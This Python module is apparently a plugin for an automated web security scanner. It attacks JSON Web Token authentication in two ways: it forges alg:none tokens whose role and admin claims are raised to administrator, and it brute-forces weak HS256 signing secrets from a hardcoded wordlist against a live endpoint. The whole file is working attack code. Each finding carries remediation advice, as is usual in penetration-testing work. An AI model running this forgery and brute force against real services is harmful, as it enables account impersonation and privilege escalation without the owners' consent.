"""
P4 - JWT (JSON Web Token) attack.
Category: A07:2025 Authentication Failures.

Two techniques, both reimplemented from scratch (no pyjwt):
  1. alg:none bypass: forge a new token with elevated claims and no signature.
     If the server accepts it (200 not 401/403), the JWT library skips validation.
  2. HS256 weak-secret brute force: try a short wordlist of common secrets,
     re-sign the original payload, and probe the endpoint.

Requires a JWT token already in ctx.extra["auth_token"] (captured by bruteforce).
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json

import httpx

from core import AttackPlugin, Context, Finding, Severity, Target, register

WEAK_SECRETS = [
    "secret", "password", "123456", "jwt_secret", "supersecret",
    "your-256-bit-secret", "changeme", "admin", "key", "jwt",
    "s3cr3t", "token", "p@ssword", "letmein", "1234567890",
]


def _b64url_decode(s: str) -> bytes:
    s += "=" * (4 - len(s) % 4)
    return base64.urlsafe_b64decode(s)


def _b64url_encode(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def _forge_none(token: str) -> str | None:
    """Strip the signature and set alg to none to bypass validation."""
    parts = token.split(".")
    if len(parts) != 3:
        return None
    try:
        header = json.loads(_b64url_decode(parts[0]))
        payload = json.loads(_b64url_decode(parts[1]))
    except Exception:
        return None
    header["alg"] = "none"
    # Try to escalate claims if recognizable fields exist.
    if "role" in payload:
        payload["role"] = "admin"
    if "admin" in payload:
        payload["admin"] = True
    if "isAdmin" in payload:
        payload["isAdmin"] = True
    new_header = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    new_payload = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    return f"{new_header}.{new_payload}."


def _forge_hs256(token: str, secret: str) -> str | None:
    """Re-sign the token with a guessed HS256 secret."""
    parts = token.split(".")
    if len(parts) != 3:
        return None
    signing_input = f"{parts[0]}.{parts[1]}".encode()
    sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    return f"{parts[0]}.{parts[1]}.{_b64url_encode(sig)}"


@register
class JwtAttackPlugin(AttackPlugin):
    name = "jwt_attack"
    owasp_category = "A07:2025 Authentication Failures"

    async def run(self, target: Target, ctx: Context) -> list[Finding]:
        token = ctx.extra.get("auth_token")
        probe_url = (ctx.extra.get("idor_url", "").replace("{id}", "1")
                     or ctx.extra.get("login_url", "")
                     or target.base_url)

        if not token:
            return [Finding(
                category=self.owasp_category,
                title="JWT attack skipped - no token captured yet",
                severity=Severity.INFO,
                evidence="Run bruteforce first to capture a JWT, then jwt_attack will test it.",
                recommendation="Ensure JWT-protected endpoints are tested after credential capture.",
                target=target.base_url, plugin=self.name,
            )]

        findings: list[Finding] = []

        async with httpx.AsyncClient(timeout=ctx.timeout, follow_redirects=False) as client:
            try:
                baseline = await client.get(
                    probe_url, headers={"Authorization": f"Bearer {token}"})
                baseline_status = baseline.status_code
            except httpx.HTTPError:
                return findings

            # Attack 1 - alg:none bypass
            forged_none = _forge_none(token)
            if forged_none:
                try:
                    r = await client.get(
                        probe_url, headers={"Authorization": f"Bearer {forged_none}"})
                    if r.status_code == 200 and r.status_code == baseline_status:
                        findings.append(Finding(
                            category=self.owasp_category,
                            title="JWT alg:none accepted - signature validation bypassed",
                            severity=Severity.CRITICAL,
                            cvss_vector="CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:N/SC:H/SI:H/SA:N",
                            cvss_score=9.3,
                            evidence=(f"Forged token with alg:none accepted on {probe_url}. "
                                      f"HTTP {r.status_code} - same as valid token. "
                                      f"Attacker can forge any identity without knowing the secret."),
                            recommendation=("Reject tokens with alg:none unconditionally. "
                                            "Pin the expected algorithm server-side - never trust the header."),
                            target=probe_url, plugin=self.name,
                            request=f"GET {probe_url}  Authorization: Bearer <forged alg:none>",
                            response=f"HTTP {r.status_code}",
                        ))
                except httpx.HTTPError:
                    pass

            # Attack 2 - HS256 weak secret brute force
            for secret in WEAK_SECRETS:
                forged = _forge_hs256(token, secret)
                if not forged:
                    continue
                try:
                    r = await client.get(
                        probe_url, headers={"Authorization": f"Bearer {forged}"})
                    if r.status_code == 200 and r.status_code == baseline_status:
                        findings.append(Finding(
                            category=self.owasp_category,
                            title=f"JWT weak secret found: '{secret}'",
                            severity=Severity.CRITICAL,
                            cvss_vector="CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:N/SC:H/SI:H/SA:N",
                            cvss_score=9.3,
                            evidence=(f"Token re-signed with secret='{secret}' was accepted on {probe_url}. "
                                      f"HTTP {r.status_code}. "
                                      f"Attacker can forge tokens for any user."),
                            recommendation=("Use a cryptographically random secret of at least 256 bits. "
                                            "Rotate the secret immediately and invalidate all existing tokens."),
                            target=probe_url, plugin=self.name,
                            request=f"GET {probe_url}  Authorization: Bearer <re-signed with '{secret}'>",
                            response=f"HTTP {r.status_code}",
                        ))
                        break
                except httpx.HTTPError:
                    pass

        if not findings:
            findings.append(Finding(
                category=self.owasp_category,
                title="JWT attack: no weakness detected",
                severity=Severity.INFO,
                evidence=(f"Tested alg:none bypass and {len(WEAK_SECRETS)} common secrets. "
                          f"All rejected by the server."),
                recommendation="Continue using strong random secrets and strict algorithm pinning.",
                target=probe_url, plugin=self.name,
            ))
        return findings
